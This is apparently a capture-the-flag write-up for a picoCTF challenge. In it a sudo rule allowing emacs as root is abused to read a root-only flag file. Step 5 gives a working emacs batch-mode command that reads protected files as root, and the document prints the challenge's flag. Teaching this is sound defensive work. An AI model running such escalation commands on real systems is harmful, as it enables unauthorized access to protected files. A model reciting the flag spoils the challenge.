# SUDO MAKE ME A SANDWICH

## Overview

This is an easy **General Skills** challenge from **picoCTF 2026**, made by *Darkraicg492*.

You log in to a small Linux server over SSH. A flag file is in your home folder, but only the `root` user can read it. The server also gives your user one `sudo` permission. The question is: what can you do with that permission?

The challenge page shows the SSH command and a temporary password for the instance. The password changes, so it is not written in this write-up.

## Goal

Use a limited `sudo` permission to read a file that belongs to root.

## Tools Used

| Tool | What it does |
| --- | --- |
| `ssh` | Opens a shell on the challenge server. |
| `ls -la` | Shows file permissions. |
| `sudo -l` | Lists the commands your user may run with `sudo`. |
| `emacs` | A text editor - and much more. |

## Important Concepts

- **Users and groups:** every process runs as a user. `ctf-player` is a normal user; `root` can do everything.
- **File permissions:** `-r--r----- root root` means only root (and the root group) can read the file.
- **sudo:** a tool that lets a user run one command as another user (usually root).
- **sudoers policy:** the list of allowed commands. Here it allows `/bin/emacs` without a password.
- **Why an editor is dangerous:** editors can run shell commands, open any file and start subprocesses. Allowing one through `sudo` is almost like allowing a root shell.

## Step-by-Step Explanation

### Step 1: Open the challenge

![The SUDO MAKE ME A SANDWICH challenge page](images/challenge-overview.png)

Launch the instance. The page shows an `ssh` command, a user, a port, and a password.

### Step 2: Log in

```bash
ssh -p <port> ctf-player@<host>
```

Enter the password from the challenge page when asked.

### Step 3: Look at the flag file

```bash
ls -la
```

```text
-r--r----- 1 root root 31 ... flag.txt
```

You can see the file, but you cannot read it:

```bash
cat flag.txt
```

```text
cat: flag.txt: Permission denied
```

### Step 4: Check what sudo allows

```bash
sudo -l
```

```text
User ctf-player may run the following commands on challenge:
    (ALL) NOPASSWD: /bin/emacs
```

You may run `emacs` as root, without a password.

### Step 5: Use emacs to read the file

`emacs` has a batch mode. It can run Lisp expressions and use shell functions. One expression opens the file as root and prints it:

```bash
sudo -n /bin/emacs --batch --eval '(progn (find-file "/home/ctf-player/flag.txt") (princ (buffer-string)))'
```

What this does:

- `sudo -n /bin/emacs` runs the allowed editor as root.
- `--batch` means "no screen, run non-interactively".
- `--eval` runs one Lisp expression.
- `find-file` opens the file (as root, so the permissions do not stop it).
- `princ` prints the buffer contents.

The output is the flag.

## Result

```text
academy{ju57_5ud0_17_729b5dc5}
```

## What We Learned

- A narrow `sudo` rule is not always narrow. An editor is a powerful program.
- `sudo -l` is the first command to run after getting a shell.
- Never grant `sudo` on editors, pagers, interpreters, or anything that can spawn a shell.
- For defenders: use `sudoedit` with a strict file list, drop privileges, and review `sudoers` rules as carefully as passwords.
